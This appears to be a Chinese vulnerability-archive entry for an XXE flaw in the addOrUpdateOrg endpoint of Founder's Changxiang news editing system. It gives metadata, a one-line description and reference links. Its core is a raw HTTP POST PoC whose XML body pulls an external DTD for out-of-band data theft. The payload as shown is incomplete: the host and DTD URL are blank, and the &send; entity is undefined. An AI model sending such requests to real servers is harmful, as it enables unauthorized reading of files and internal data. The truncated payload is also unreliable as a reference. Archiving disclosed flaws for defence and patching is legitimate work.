---
title: 方正畅享 /newsedit/api/orgUser/addOrUpdateOrg XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 方正
product: 方正畅享
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/wy8nuPigpZMNto2hgkHrriDX6Mg_P-4GP23s7PPiKsxd7S4CbD7gUoPbiaYRyFHePQ9IRmZv118jyDdwN9kYdHBdQJBog91gKJk7y6SuNWW4aMrVhhJfnxEa0EXjECqA8V6IsqNACX8C
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3284701.html
- http://152.67.113.27/articles/%E3%80%90%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E3%80%91%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F+addOrUpdateOrg+XXE%E6%BC%8F%E6%B4%9E_11216525_csdn.html
- https://cn-sec.com/archives/3341654.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.6cloudtech.com/portal/article/index/id/1334.html
---

# 方正畅享 /newsedit/api/orgUser/addOrUpdateOrg XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wy8nuPigpZMNto2hgkHrriDX6Mg_P-4GP23s7PPiKsxd7S4CbD7gUoPbiaYRyFHePQ9IRmZv118jyDdwN9kYdHBdQJBog91gKJk7y6SuNWW4aMrVhhJfnxEa0EXjECqA8V6IsqNACX8C) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：方正畅享
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统是一款以内容资产为核心的智能化融合媒体业务平台。方正畅享 /newsedit/api/orgUser/addOrUpdateOrg 存在XML外部实体注入漏洞

## PoC

```http
POST /newsedit/api/orgUser/addOrUpdateOrg HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 153
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

xmlStr=<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE syscode SYSTEM "http://">
<M><syscode>&send;</syscode></M>
```

独立文件：[`pocs/2026/2026_方正畅享-newsedit-api-orguser-addorupdateorg-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_方正畅享-newsedit-api-orguser-addorupdateorg-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3284701.html
- http://152.67.113.27/articles/%E3%80%90%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E3%80%91%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F+addOrUpdateOrg+XXE%E6%BC%8F%E6%B4%9E_11216525_csdn.html
- https://cn-sec.com/archives/3341654.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.6cloudtech.com/portal/article/index/id/1334.html
